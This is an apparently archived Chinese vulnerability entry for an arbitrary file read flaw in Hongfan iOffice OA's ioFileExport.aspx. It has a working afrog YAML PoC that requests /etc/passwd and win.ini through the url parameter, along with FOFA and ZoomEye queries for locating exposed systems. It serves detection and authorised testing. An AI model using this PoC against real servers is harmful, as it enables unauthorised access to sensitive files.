---
title: 'ioffice-oa-iofileexport-read-file: 红帆OA ioFileExport.aspx 任意文件读取漏洞'
cve: ''
severity: 高危
type: ''
vendor: 红帆
product: ioffice-oa-iofileexport-read-file
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/ioffice-oa-iofileexport-read-file.yaml
biupoc_url: https://poc.biu.life/ti/Sqv5QVKKcjkmB-CtUrEVaU0jY_z9GmWJqFyDTwHrjpHvpJKmf7M6fz4X7hfRZOj7ksG5bjdeV8TciOkB_BVCVY2RfJMjg_hLvCaJkOivfpvyhdi3HWCJRMCSOTrbn2kg3i9OzP4ExJdFxg
references:
- https://github.com/Threekiii/Vulnerability-Wiki/blob/master/docs-base/docs/oa/%E7%BA%A2%E5%B8%86OA-ioFileExport.aspx-%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96%E6%BC%8F%E6%B4%9E.md
- https://www.xsssql.com/article/93.html
- https://github.com/projectdiscovery/nuclei-templates/issues/7987
- https://stack.chaitin.com/poc/detail/145
- https://github.com/D2550/ioffice_exp
- https://github.com/sbsbzainl/yakit-poc/blob/main/ioffice-oa-LFI.yaml
---

# ioffice-oa-iofileexport-read-file: 红帆OA ioFileExport.aspx 任意文件读取漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/Sqv5QVKKcjkmB-CtUrEVaU0jY_z9GmWJqFyDTwHrjpHvpJKmf7M6fz4X7hfRZOj7ksG5bjdeV8TciOkB_BVCVY2RfJMjg_hLvCaJkOivfpvyhdi3HWCJRMCSOTrbn2kg3i9OzP4ExJdFxg) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：ioffice-oa-iofileexport-read-file
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

红帆OA ioFileExport.aspx文件存在任意文件读取漏洞，攻击者通过漏洞可以获取服务器敏感信息fofa: app="红帆-ioffice"zoomeye: app:"红帆 ioffice"

## PoC

```yaml
id: ioffice-oa-iofileexport-read-file

info:
  name: 红帆OA ioFileExport.aspx 任意文件读取漏洞
  author: zan8in
  severity: high
  verified: true
  description: |-
    红帆OA ioFileExport.aspx文件存在任意文件读取漏洞，攻击者通过漏洞可以获取服务器敏感信息
    fofa: app="红帆-ioffice"
    zoomeye: app:"红帆 ioffice"
  tags: ioffice,hongfan,fileread
  created: 2023/10/27

rules:
  r0:
    request:
      method: GET
      path: /iOffice/prg/set/iocom/ioFileExport.aspx?url=/etc/passwd&filename=test.txt&ContentType=application/octet-stream
    expression: response.status == 200 && "root:.*?:[0-9]*:[0-9]*:".bmatches(response.body)
  r1:
    request:
      method: GET
      path: /iOffice/prg/set/ioCom/ioFileExport.aspx?url=C:/Windows/win.ini
    expression: response.status == 200 && response.body.bcontains(b"bit app support") && response.body.bcontains(b"fonts") && response.body.bcontains(b"extensions")
expression: r0() || r1()
```

独立文件：[`pocs/2025/2025_ioffice-oa-iofileexport-read-file-红帆oa-iofileexport-aspx-任意文件读取漏洞.yaml`](../../pocs/2025/2025_ioffice-oa-iofileexport-read-file-红帆oa-iofileexport-aspx-任意文件读取漏洞.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/ioffice-oa-iofileexport-read-file.yaml
- https://github.com/Threekiii/Vulnerability-Wiki/blob/master/docs-base/docs/oa/%E7%BA%A2%E5%B8%86OA-ioFileExport.aspx-%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96%E6%BC%8F%E6%B4%9E.md
- https://www.xsssql.com/article/93.html
- https://github.com/projectdiscovery/nuclei-templates/issues/7987
- https://stack.chaitin.com/poc/detail/145
- https://github.com/D2550/ioffice_exp
- https://github.com/sbsbzainl/yakit-poc/blob/main/ioffice-oa-LFI.yaml
